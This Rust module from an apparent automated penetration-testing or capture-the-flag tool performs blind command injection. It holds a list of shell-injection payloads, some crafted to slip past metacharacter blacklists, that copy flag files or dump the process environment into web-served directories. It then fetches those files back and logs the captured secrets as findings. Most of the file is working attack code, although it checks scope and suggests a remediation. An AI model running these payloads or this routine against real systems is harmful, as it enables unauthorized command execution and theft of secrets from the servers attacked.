//! Blind command-injection exfiltration.
//!
//! When a command's stdout is suppressed, copy the flag into a web-served
//! static directory and fetch it back. Works for the common
//! `/ping`, `/host`, and `ip_address`-style endpoints.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, ParamLocation, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum CmdExfilError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct CmdExfilInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct CmdExfilSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const PAYLOADS: &[&str] = &[
    // Direct output when the wrapper interpolates the value inside double
    // quotes and the caller reflects the command output.
    "http://127.0.0.1:1/\"; printenv FLAG; #",
    "http://127.0.0.1:1/\"; cat /flag; #",
    "http://127.0.0.1:1/\"; cat /FLAG.txt; #",
    "http://127.0.0.1:1/\"; cat /app/flag.txt; #",
    "http://127.0.0.1:1/\"; env; #",
    "127.0.0.1\"; printenv FLAG; #",
    // Environment-only flags: write the process environment into the web root.
    "127.0.0.1\"; mkdir -p static; cp /app/flag.txt static/dh_flag.txt; #",
    "127.0.0.1\"; mkdir -p static; printenv FLAG > static/dh_flag.txt; #",
    "127.0.0.1\"; mkdir -p static; cp /flag.txt static/dh_flag.txt; #",
    "127.0.0.1\"; mkdir -p static; cp /FLAG.txt static/dh_flag.txt; #",
    "127.0.0.1; printenv FLAG > static/dh_flag.txt",
    "127.0.0.1; env > static/dh_env.txt",
    "127.0.0.1; echo $FLAG > static/dh_flag.txt",
    "127.0.0.1; `printenv FLAG` > static/dh_flag.txt",
    // No `>`, `|`, or `&`: these payloads must survive shell-metacharacter
    // blacklists while still copying the flag into the web root.
    "127.0.0.1; cp /FLAG.txt static/dh_flag.txt",
    "127.0.0.1; cp /flag.txt static/dh_flag.txt",
    "127.0.0.1; cp /FLAG.txt /app/static/dh_flag.txt",
    "127.0.0.1; cp /FLAG.txt /var/www/html/static/dh_flag.txt",
    "127.0.0.1; `cp /FLAG.txt static/dh_flag.txt`",
    "127.0.0.1; cp /FLAG.txt static/uploads/dh_flag.txt",
    "127.0.0.1; cp /app/flag.txt static/dh_flag.txt",
];

const FETCH_PATHS: &[&str] = &[
    "/static/dh_flag.txt",
    "/static/dh_env.txt",
    "/static/f.txt",
    "/dh_flag.txt",
    "/uploads/dh_flag.txt",
    "/static/uploads/dh_flag.txt",
    "/static/flag.txt",
];

fn commandish(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    [
        "ip", "host", "ping", "domain", "target", "cmd", "exec", "command", "address", "url",
    ]
    .iter()
    .any(|keyword| name.contains(keyword))
}

pub async fn run(input: CmdExfilInput) -> Result<CmdExfilSummary, CmdExfilError> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| CmdExfilError::Setup(error.to_string()))?;
    let assets = input.store.list_assets(input.engagement_id)?;
    let mut endpoints = input.store.list_endpoints(input.engagement_id)?;
    // Prefer real handlers; the Werkzeug debugger exposes `cmd`/`f` query
    // parameters on every path and would otherwise consume the whole budget.
    endpoints.retain(|endpoint| {
        !endpoint
            .params
            .iter()
            .any(|param| param.name.contains("__debugger__"))
    });
    endpoints.sort_by_key(|endpoint| u8::from(!endpoint.method.eq_ignore_ascii_case("POST")));
    let mut summary = CmdExfilSummary::default();

    for endpoint in &endpoints {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Some(asset) = assets.iter().find(|asset| asset.id == endpoint.asset_id) else {
            continue;
        };
        let origin = asset.value.trim_end_matches('/').to_string();
        let parameters: Vec<_> = endpoint
            .params
            .iter()
            .filter(|param| commandish(&param.name))
            .collect();
        if parameters.is_empty() {
            continue;
        }
        for param in parameters {
            if summary.attempted >= input.max_requests {
                break;
            }
            let mut last_status = 0_u16;
            for payload in PAYLOADS {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let mut url = match Url::parse(&format!("{origin}{}", endpoint.path)) {
                    Ok(url) => url,
                    Err(_) => continue,
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    break;
                }
                let is_json = param.location == ParamLocation::Json
                    || endpoint
                        .content_type
                        .as_deref()
                        .map(|value| value.to_ascii_lowercase().contains("json"))
                        .unwrap_or(false);
                let body = match param.location {
                    ParamLocation::Json => {
                        let mut object = serde_json::Map::new();
                        object.insert(param.name.clone(), json!(payload));
                        Some(serde_json::to_string(&object)?)
                    }
                    ParamLocation::Query => {
                        url.query_pairs_mut().append_pair(&param.name, payload);
                        None
                    }
                    _ => {
                        let mut serializer = url::form_urlencoded::Serializer::new(String::new());
                        for other in &endpoint.params {
                            if other.name != param.name
                                && matches!(
                                    other.location,
                                    ParamLocation::Body | ParamLocation::Json
                                )
                            {
                                serializer.append_pair(
                                    &other.name,
                                    other.sample.as_deref().unwrap_or("test"),
                                );
                            }
                        }
                        serializer.append_pair(&param.name, payload);
                        Some(serializer.finish())
                    }
                };
                let mut builder = match endpoint.method.to_ascii_uppercase().as_str() {
                    "POST" => client.post(url.clone()),
                    "PUT" => client.put(url.clone()),
                    _ => client.get(url.clone()),
                };
                for (name, value) in &input.session_headers {
                    builder = builder.header(name, value);
                }
                if let Some(body) = body {
                    builder = builder
                        .header(
                            reqwest::header::CONTENT_TYPE,
                            if is_json {
                                "application/json"
                            } else {
                                "application/x-www-form-urlencoded"
                            },
                        )
                        .body(body);
                }
                summary.attempted += 1;
                if std::env::var_os("DEADHAND_CMDEXFIL_DEBUG").is_some() {
                    eprintln!(
                        "[cmdexfil] {} {} param={} payload={payload}",
                        endpoint.method, url, param.name
                    );
                }
                if let Ok(response) = builder.send().await {
                    last_status = response.status().as_u16();
                    let text = response.text().await.unwrap_or_default();
                    if std::env::var_os("DEADHAND_CMDEXFIL_DEBUG").is_some() {
                        eprintln!(
                            "[cmdexfil] status={last_status} body={}",
                            text.chars().take(120).collect::<String>()
                        );
                    }
                    if let Some(flag) = dh_core::flag::find_flag(&text) {
                        let finding =
                            create_finding(&input, endpoint.path.as_str(), &flag, last_status)?;
                        summary.flag = Some(flag);
                        summary.finding_id = Some(finding);
                        return Ok(summary);
                    }
                }
            }

            for path in FETCH_PATHS {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                if std::env::var_os("DEADHAND_CMDEXFIL_DEBUG").is_some() {
                    eprintln!("[cmdexfil-fetch] {url}");
                }
                let mut builder = client.get(url);
                for (name, value) in &input.session_headers {
                    builder = builder.header(name, value);
                }
                let Ok(response) = builder.send().await else {
                    continue;
                };
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, path, &flag, last_status)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    Ok(summary)
}

async fn scope_ok(scope: &Scope, budget: &BudgetTracker, url: &Url) -> Result<bool, CmdExfilError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| CmdExfilError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &CmdExfilInput,
    path: &str,
    flag: &str,
    status: u16,
) -> Result<FindingId, CmdExfilError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| CmdExfilError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("blind command injection exfiltrated via {path}"),
        class: VulnClass::CommandInjection,
        cwe: Some("CWE-78".to_string()),
        endpoint_id: None,
        param: None,
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A shell command copied the flag into a web-served directory and the file was retrievable."
                .to_string(),
        ),
        remediation: Some(
            "Never pass user input to a shell; use an allow-list of hosts and structured process arguments."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "cmd-exfil".to_string(),
        validated_by: Some("cmd-exfil".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "path": path,
        "flag": flag,
        "response_status": status,
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("cmd-exfil-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "cmd-exfil"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "cmd-exfil",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
